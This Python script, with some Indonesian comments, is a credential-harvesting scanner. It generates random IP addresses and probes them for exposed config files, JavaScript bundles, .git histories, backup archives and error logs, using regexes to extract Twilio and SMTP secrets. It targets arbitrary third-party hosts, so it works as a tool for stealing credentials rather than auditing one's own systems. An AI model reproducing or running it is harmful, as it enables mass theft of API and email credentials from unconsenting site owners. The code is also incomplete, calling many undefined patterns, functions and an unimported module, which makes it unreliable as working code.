#!/usr/bin/env python3

import requests
import re
import threading
from concurrent.futures import ThreadPoolExecutor
from colorama import init, Fore
import time
import json

class AdvancedCredentialScanner:
    def __init__(self):
        self.session = requests.Session()
        self.session.verify = False
        self.session.timeout = 5
        self.found = []
        self.lock = threading.Lock()
        
        # Semua pattern yang sudah didefinisikan di atas
        self.all_patterns = {
            'twilio': twilio_patterns,
            'smtp': smtp_patterns,
            'js': js_patterns,
            'git': git_patterns,
            'backup': backup_files,
            'logs': error_logs
        }
        
    def scan_website(self, url):
        """Comprehensive website scan"""
        results = []
        
        # 1. Scan file konfigurasi umum
        for config_file in self.get_config_files():
            result = self.check_url(url + config_file)
            if result:
                results.append(result)
        
        # 2. Scan JavaScript files
        js_result = self.scan_javascript(url)
        if js_result:
            results.append(js_result)
        
        # 3. Check .git exposure
        git_result = self.check_git_exposure(url)
        if git_result:
            results.append(git_result)
        
        # 4. Scan backup files
        backup_result = self.scan_backups(url)
        if backup_result:
            results.append(backup_result)
        
        # 5. Check error logs
        logs_result = self.check_error_logs(url)
        if logs_result:
            results.append(logs_result)
        
        return results
    
    def scan_javascript(self, url):
        """Extract credentials from JS files"""
        js_files = [
            '/js/app.js', '/js/main.js', '/assets/js/config.js',
            '/static/js/bundle.js', '/js/twilio.js', '/js/email.js'
        ]
        
        for js_file in js_files:
            try:
                resp = self.session.get(url + js_file)
                if resp.status_code == 200:
                    content = resp.text
                    for pattern in js_patterns:
                        matches = re.findall(pattern, content, re.IGNORECASE)
                        if matches:
                            return {
                                'type': 'javascript',
                                'file': js_file,
                                'matches': matches
                            }
            except:
                continue
        return None
    
    def check_git_exposure(self, url):
        """Check if .git directory is exposed"""
        git_files = [
            '/.git/config',
            '/.git/HEAD',
            '/.git/logs/HEAD'
        ]
        
        for git_file in git_files:
            try:
                resp = self.session.get(url + git_file)
                if resp.status_code == 200 and 'repository' in resp.text:
                    # Try to extract credentials from git history
                    commits = self.get_git_commits(url)
                    if commits:
                        return {
                            'type': 'git',
                            'file': git_file,
                            'commits': commits
                        }
            except:
                continue
        return None
    
    def get_git_commits(self, url):
        """Extract commit history from exposed git"""
        try:
            # Get commit list
            resp = self.session.get(url + '/.git/logs/HEAD')
            if resp.status_code == 200:
                commits = []
                for line in resp.text.split('\n'):
                    if 'commit' in line.lower():
                        # Extract commit hash and message
                        parts = line.split()
                        if len(parts) > 1:
                            commit_hash = parts[1]
                            # Get commit details
                            commit_url = f"{url}/.git/objects/{commit_hash[:2]}/{commit_hash[2:]}"
                            commits.append({
                                'hash': commit_hash,
                                'url': commit_url
                            })
                return commits[:10]  # Return last 10 commits
        except:
            pass
        return None
    
    def scan_backups(self, url):
        """Check for backup files"""
        backup_extensions = [
            '.zip', '.tar.gz', '.sql', '.bak', '.old',
            '.backup', '.copy', '~', '.swp'
        ]
        
        for ext in backup_extensions:
            for base in ['backup', 'site', 'db', 'database', 'www']:
                try:
                    backup_url = f"{url}/{base}{ext}"
                    resp = self.session.head(backup_url)
                    if resp.status_code == 200:
                        # File exists, try to download preview
                        file_size = resp.headers.get('content-length', 0)
                        return {
                            'type': 'backup',
                            'url': backup_url,
                            'size': file_size
                        }
                except:
                    continue
        return None
    
    def check_error_logs(self, url):
        """Check error logs for credential exposure"""
        log_files = [
            '/error_log', '/logs/error.log',
            '/storage/logs/laravel.log',
            '/wp-content/debug.log'
        ]
        
        for log_file in log_files:
            try:
                resp = self.session.get(url + log_file)
                if resp.status_code == 200:
                    content = resp.text[-5000:]  # Last 5000 chars
                    # Look for error messages with credentials
                    for pattern in error_patterns:
                        matches = re.findall(pattern, content, re.IGNORECASE)
                        if matches:
                            return {
                                'type': 'error_log',
                                'file': log_file,
                                'matches': matches
                            }
            except:
                continue
        return None
    
    def generate_targets(self, count=1000):
        """Generate random IPs"""
        targets = []
        for _ in range(count):
            ip = f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            targets.append(ip)
        return targets

def main():
    scanner = AdvancedCredentialScanner()
    
    print(f"{Fore.CYAN}Advanced Credential Scanner")
    print(f"{Fore.YELLOW}Methods: .env, JS files, Git, Backups, Error Logs{Fore.RESET}")
    
    # Pilih metode
    print("\n1. Scan from file")
    print("2. Generate random IPs")
    print("3. Focus on Twilio only")
    print("4. Focus on SMTP only")
    print("5. Deep scan (all methods)")
    
    choice = input("Select: ")
    
    if choice == '3':
        # Focus Twilio - tambahkan pattern khusus
        scanner.all_patterns = {'twilio': twilio_patterns}
    elif choice == '4':
        # Focus SMTP
        scanner.all_patterns = {'smtp': smtp_patterns}
    
    # Jalankan scan
    targets = load_targets()  # Load dari file atau generate
    results = scanner.scan_targets(targets)
    
    # Save results
    save_results(results)
